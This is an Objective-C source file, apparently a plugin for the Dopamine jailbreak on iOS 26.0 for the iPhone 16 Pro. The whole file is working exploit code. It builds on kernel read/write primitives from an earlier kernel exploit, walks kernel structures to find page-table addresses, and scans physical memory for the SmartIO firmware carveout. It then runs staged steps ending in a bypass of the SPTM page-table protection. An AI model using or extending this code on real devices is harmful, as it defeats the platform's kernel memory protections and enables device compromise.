/*
 * smartio_sptm.m — SmartIO SPTM bypass plugin for Dopamine
 * iOS 26.0 (23A341) / t8140 / iPhone 16 Pro
 *
 * Glue layer between Dopamine's plugin system and the SmartIO firmware stage.
 * Discovers the SmartIO firmware carveout in DRAM, verifies it, then invokes
 * the appropriate stage (read-only probe → write proof → full bypass).
 *
 * Prerequisites (guaranteed by Dopamine before this plugin runs):
 *   - Kernel exploit (silentIO.m) has registered kread/kwrite primitives
 *   - libjailbreak info + translation modules are initialized
 *   - IOSurface primitives (kalloc, kmap) are registered
 */
#import <Foundation/Foundation.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <stdbool.h>
#include <os/log.h>

#include "primitives.h"
#include "translation.h"
#include "info.h"
#include "kernel.h"
#include "pte.h"
#include "kernel_offsets_26_0.h"
#include "smartio_fw_offsets.h"
#include "smartio_stage.h"

#define SLOG(fmt, ...) do { \
    NSLog(@"[sptm] " fmt, ##__VA_ARGS__); \
} while(0)

extern int smartio_fw_stage_init(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_fw_stage_probe(void);
extern int smartio_fw_write64(uint64_t pa, uint64_t val);

extern int smartio_physrw_bootstrap(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_phase1_run(uint64_t carveout_pa, uint64_t carveout_size);

extern int smartio_stage_b_run(void);
extern int smartio_stage_c_run(uint64_t carveout_pa, uint64_t carveout_size);

// ================================================================
// Safe kread64 — returns 0 on failure instead of panicking
// ================================================================

static uint64_t safe_kread64(uint64_t kva)
{
    if (kva < 0xfffffff000000000ULL || kva == 0) {
        SLOG("safe_kread64: rejecting suspicious KVA %llx", (unsigned long long)kva);
        return 0;
    }
    return kread64(kva);
}

// ================================================================
// Carveout Discovery
// ================================================================

static int verify_carveout_at(uint64_t pa)
{
    int checks = 0;

    uint64_t pb_kva = phystokv(pa + FW_PATCHBAY_VM);
    uint64_t tag_raw = safe_kread64(pb_kva);
    uint8_t b0 = tag_raw & 0xFF;
    uint8_t b1 = (tag_raw >> 8) & 0xFF;

    if (b0 >= 'A' && b0 <= 'Z' && b1 >= 'A' && b1 <= 'z') {
        uint32_t sz = (uint32_t)(safe_kread64(pb_kva + 4) & 0xFFFFFFFF);
        if (sz > 0 && sz <= 256) {
            SLOG("check1: patchbay tag OK, entry size=%u", sz);
            checks++;
        }
    }

    uint64_t pt_kva = phystokv(pa + FW_PAGE_TABLES_VM);
    uint64_t l1e = safe_kread64(pt_kva);

    if ((l1e & 3) == 3) {
        uint64_t l1e_pa = l1e & PTE_L3_OUT_MASK;
        if (l1e_pa >= pa && l1e_pa < pa + FW_IMAGE_SIZE_MAX) {
            SLOG("check2: L1[0]=%llx -> PA %llx within carveout OK",
                 (unsigned long long)l1e, (unsigned long long)l1e_pa);
            checks++;
        }
    }

    uint64_t img_kva = phystokv(pa);
    for (uint64_t off = 0xE8; off + FRAME_SIZE <= FW_IMAGE_SIZE_MAX; off += FRAME_SIZE) {
        uint64_t val = safe_kread64(img_kva + off);
        if (val == FRAME_WATERMARK) {
            SLOG("check3: watermark at +%llx OK", (unsigned long long)off);
            checks++;
            break;
        }
    }

    if (checks < 3) {
        for (uint64_t off = 0xE8; off + 8 <= 0x80000 && checks < 3; off += 0x100) {
            uint64_t val = safe_kread64(img_kva + off);
            if (val == FRAME_WATERMARK) {
                SLOG("check3: watermark at +%llx (broad) OK", (unsigned long long)off);
                checks++;
                break;
            }
        }
    }

    SLOG("structural verification: %d/3", checks);
    return checks >= 2 ? 0 : -1;
}

static uint64_t discover_carveout(void)
{
    SLOG("=== SmartIO Carveout Discovery ===");

    uint64_t proc = proc_find(getpid());
    if (!proc) {
        SLOG("FAIL: proc_find returned 0");
        return 0;
    }
    SLOG("proc_find OK: %llx", (unsigned long long)proc);

    uint64_t task = proc_task(proc);
    SLOG("proc_task: %llx", (unsigned long long)task);

    uint64_t map_off = koffsetof(task, map);
    SLOG("koffsetof(task,map)=%llx", (unsigned long long)map_off);

    uint64_t vm_map = kread_ptr(task + map_off);
    SLOG("vm_map: %llx", (unsigned long long)vm_map);

    uint64_t pmap_off = koffsetof(vm_map, pmap);
    SLOG("koffsetof(vm_map,pmap)=%llx", (unsigned long long)pmap_off);

    uint64_t pmap = kread_ptr(vm_map + pmap_off);
    SLOG("pmap: %llx", (unsigned long long)pmap);
    if (!pmap) {
        SLOG("FAIL: pmap is NULL");
        return 0;
    }

    uint64_t ttep_off = koffsetof(pmap, ttep);
    SLOG("koffsetof(pmap,ttep)=%llx", (unsigned long long)ttep_off);

    uint64_t ttep_pa = kread64(pmap + ttep_off);
    SLOG("ttep_pa: %llx", (unsigned long long)ttep_pa);
    if (!ttep_pa) {
        SLOG("FAIL: ttep_pa is zero");
        return 0;
    }

    /* Sanity: verify phystokv + kread64 round-trip works */
    uint64_t sanity_kva = phystokv(ttep_pa);
    SLOG("phystokv(ttep_pa)=%llx — testing kread64...", (unsigned long long)sanity_kva);
    uint64_t sanity_val = kread64(sanity_kva);
    SLOG("kread64(sanity) = %llx — primitives OK", (unsigned long long)sanity_val);

    /*
     * Scan range: 1GB window around ttep_pa (reduced from 8GB to avoid
     * hitting unmapped PA regions that cause kernel translation faults).
     * Carveouts are iBoot-allocated near the top of DRAM, so searching
     * ±512MB from ttep should cover them.
     */
    uint64_t dram_base = ttep_pa & ~0x1FFFFFFFULL;   /* 512MB align */
    uint64_t scan_start = (dram_base > 0x20000000ULL) ? dram_base - 0x20000000ULL : 0;
    uint64_t scan_end   = dram_base + 0x40000000ULL;  /* +1GB from aligned base */
    uint64_t step       = FW_CARVEOUT_MAP_SIZE;
    uint64_t total      = (scan_end - scan_start) / step;

    SLOG("scan range: %llx..%llx (%llu candidates, step %llx)",
         (unsigned long long)scan_start,
         (unsigned long long)scan_end,
         (unsigned long long)total,
         (unsigned long long)step);

    uint64_t candidates[32];
    int ncand = 0;
    int scanned = 0;

    for (uint64_t pa = scan_start; pa < scan_end && ncand < 32; pa += step) {
        uint64_t kva = phystokv(pa + FW_PATCHBAY_VM);
        if (kva < 0xfffffff000000000ULL) continue;

        uint64_t tag_raw = safe_kread64(kva);
        scanned++;

        uint8_t b0 = tag_raw & 0xFF;
        uint8_t b1 = (tag_raw >> 8) & 0xFF;

        if (b0 >= 'A' && b0 <= 'Z' && b1 >= 'A' && b1 <= 'z') {
            SLOG("candidate %d: PA=%llx tag=%c%c", ncand,
                 (unsigned long long)pa, b0, b1);
            candidates[ncand++] = pa;
        }

        if (scanned % 256 == 0) {
            SLOG("scan progress: %d/%llu checked, %d candidates",
                 scanned, (unsigned long long)total, ncand);
        }
    }

    SLOG("quick scan done: %d scanned, %d candidate(s)", scanned, ncand);

    for (int i = 0; i < ncand; i++) {
        SLOG("verifying candidate %d: PA=%llx", i, (unsigned long long)candidates[i]);
        if (verify_carveout_at(candidates[i]) == 0) {
            SLOG("CARVEOUT VERIFIED: PA=%llx KVA=%llx",
                 (unsigned long long)candidates[i],
                 (unsigned long long)phystokv(candidates[i]));
            return candidates[i];
        }
    }

    SLOG("no verified carveout in ±1GB range — trying extended 4GB scan...");

    /* Extended scan if narrow search failed: 4GB from ttep base */
    uint64_t ext_start = ttep_pa & ~0x3FFFFFFFULL;
    uint64_t ext_end   = ext_start + 0x100000000ULL;

    for (uint64_t pa = ext_start; pa < ext_end && ncand < 32; pa += step) {
        if (pa >= scan_start && pa < scan_end) continue;
        uint64_t kva = phystokv(pa + FW_PATCHBAY_VM);
        if (kva < 0xfffffff000000000ULL) continue;

        uint64_t tag_raw = safe_kread64(kva);
        uint8_t b0 = tag_raw & 0xFF;
        uint8_t b1 = (tag_raw >> 8) & 0xFF;

        if (b0 >= 'A' && b0 <= 'Z' && b1 >= 'A' && b1 <= 'z') {
            SLOG("ext candidate: PA=%llx", (unsigned long long)pa);
            if (verify_carveout_at(pa) == 0) {
                SLOG("CARVEOUT VERIFIED (extended): PA=%llx", (unsigned long long)pa);
                return pa;
            }
        }
    }

    SLOG("FAIL: no verified carveout found");
    return 0;
}

// ================================================================
// Dopamine Plugin Interface
// ================================================================

int exploit_init(const char *flavor)
{
    SLOG("============================================");
    SLOG("SmartIO SPTM Bypass — A18 Pro (t8140)");
    SLOG("iOS 26.0 (23A341) / xnu-12377");
    SLOG("flavor=%s", flavor ? flavor : "(null)");
    SLOG("SMARTIO_MAX_STAGE=%d", SMARTIO_MAX_STAGE);
    SLOG("============================================");

    uint64_t carveout_pa = discover_carveout();
    if (!carveout_pa) {
        SLOG("FAIL: SmartIO firmware carveout not found");
        return -1;
    }

    SLOG("carveout PA=%llx size=%llx",
         (unsigned long long)carveout_pa,
         (unsigned long long)FW_CARVEOUT_MAP_SIZE);

    int r;

#if SMARTIO_MAX_STAGE >= 5
    SLOG("=== Stage 5: Full SPTM bypass bootstrap ===");
    r = smartio_physrw_bootstrap(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    if (r != 0) {
        SLOG("bootstrap failed: %d", r);
        return r;
    }
    SLOG("SPTM bypass complete — physrw_pte active");
    return 0;

#elif SMARTIO_MAX_STAGE >= 3
    SLOG("=== Stage 3: .ips gold-standard proof ===");
    r = smartio_fw_stage_init(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    if (r != 0) {
        SLOG("fw_stage_init failed: %d", r);
        return r;
    }
    r = smartio_stage_c_run(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    SLOG("stage C returned: %d", r);
    return r;

#elif SMARTIO_MAX_STAGE >= 2
    SLOG("=== Stage 2: Firmware write mechanism proof ===");
    r = smartio_fw_stage_init(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    if (r != 0) {
        SLOG("fw_stage_init failed: %d", r);
        return r;
    }
    r = smartio_fw_stage_probe();
    if (r != 0) {
        SLOG("phase-1 probe failed: %d (not writable)", r);
        return r;
    }
    r = smartio_stage_b_run();
    SLOG("stage B returned: %d", r);
    return r;

#else
    SLOG("=== Stage 1: Read-only probe (zero writes) ===");
    r = smartio_phase1_run(carveout_pa, FW_CARVEOUT_MAP_SIZE);
    SLOG("phase1 returned: %d", r);
    SLOG("Stage 1 complete — returning failure to halt bootstrap");
    SLOG("(this is intentional: stage 1 is diagnostic only)");
    return -99;
#endif
}

int exploit_deinit(void)
{
    SLOG("exploit_deinit");
    return 0;
}
